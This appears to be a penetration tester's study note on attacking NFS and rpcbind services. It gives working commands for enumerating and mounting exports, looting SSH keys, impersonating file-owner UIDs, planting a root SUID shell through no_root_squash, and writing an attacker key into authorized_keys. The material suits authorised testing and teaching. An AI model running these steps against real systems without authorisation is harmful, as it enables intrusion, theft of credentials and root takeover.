---
tags: [service]
---
# 111 - RPCbind / 2049 - NFS

> Network File System. Misconfigured exports let you read/write files as arbitrary UIDs — a direct foothold and
> a classic privesc (root-squash off + SUID).
> Related: [[Service Enumeration Methodology]] · [[Linux PrivEsc MOC]] · [[22 - SSH]]

## What it is
NFS shares directories over the network (Unix's answer to SMB). `rpcbind` (111) is the portmapper that tells
clients where `mountd`/`nfsd` live; NFS itself is on 2049. The security model is **trust-based**: the server
often trusts whatever UID the client claims. That's the whole vulnerability.

## Enumerate exports
```bash
nmap -p111,2049 -sV --script "rpcinfo,nfs-showmount,nfs-ls,nfs-statfs" $IP
showmount -e $IP           # list exported directories and who can mount them
```
`* ` or your subnet in the export list = you can mount it.

## Mount and loot
```bash
sudo mkdir -p /mnt/nfs
sudo mount -t nfs $IP:/exported/path /mnt/nfs -o nolock
ls -la /mnt/nfs
```
Read everything: home directories (SSH keys!), configs, source, backups.

## The privesc / write angle: root-squash and UID matching
NFS enforces permissions by **UID number**, and by default may map remote root to `nobody` (**root_squash**).
Two powerful cases:

1. **A file is owned by UID 1001 and you need to read/write it** → create a local user with UID 1001 (or `sudo`
   as one) and you now "own" the file on the mount:
   ```bash
   sudo useradd -u 1001 victim ; sudo su victim ; cat /mnt/nfs/secret
   ```
2. **`no_root_squash` is set** (check `/etc/exports` if readable, or just test) → files you create as root on the
   mount are *root-owned on the server*. Plant a **root-SUID shell**:
   ```bash
   # As root locally, on the mounted share:
   cp /bin/bash /mnt/nfs/rootbash
   chmod +s /mnt/nfs/rootbash
   # On the target (via any shell): /path/on/server/rootbash -p   → root
   ```
   This turns any writable NFS export with `no_root_squash` into instant root. → [[Linux PrivEsc MOC]]

## Foothold via authorized_keys
If a user's home is exported writable, drop your SSH key:
```bash
mkdir -p /mnt/nfs/.ssh ; cat id_rsa.pub >> /mnt/nfs/.ssh/authorized_keys
ssh -i id_rsa user@$IP        # → [[22 - SSH]]
```

## Pitfalls
- `showmount` shows exports but you still must check mountability and squash behaviour — test both read & write.
- Forgetting NFS entirely because 2049 is "just a file share."
- `mount` failing → add `-o nolock`, or try `vers=3` / `vers=4`.
